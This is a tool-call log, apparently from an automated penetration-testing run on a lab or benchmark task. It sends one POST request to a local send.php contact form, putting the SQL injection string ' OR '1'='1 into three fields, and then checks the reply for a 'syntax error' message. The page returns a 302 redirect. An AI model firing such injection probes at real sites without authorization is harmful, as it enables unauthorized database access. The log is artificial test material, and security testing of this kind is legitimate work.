# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-9
- **Identifier**: sendphp_contact_form_sqli
- **Call ID**: 3KsmnT6DtFXvX3yocwIO7BAFLWy

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: syntax error
method: POST
post-params: fullname=test&email=test@test.com&phone=' OR '1'='1&subject=' OR '1'='1&message=' OR '1'='1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32859/send.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32859/send.php)
[info] request packet (372 bytes):
POST /send.php HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 123

fullname=test&email=test%40test.com&phone=%27+OR+%271%27%3D%271&subject=%27+OR+%271%27%3D%271&message=%27+OR+%271%27%3D%271
[info] remote 127.0.0.1:32859 is open
[info] dns: 334ns, connect: 653.951µs, server: 949.853µs, total: 2.510062ms
[info] response: HTTP/1.1 302 Found (body size: 18568)
[info] response packet [size:18756] saved to /home/djx/yakit-projects/temp/http-response-3155258162.txt
[info] response packet too large (18756 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: syntax error
``````````

## STDERR

(empty)
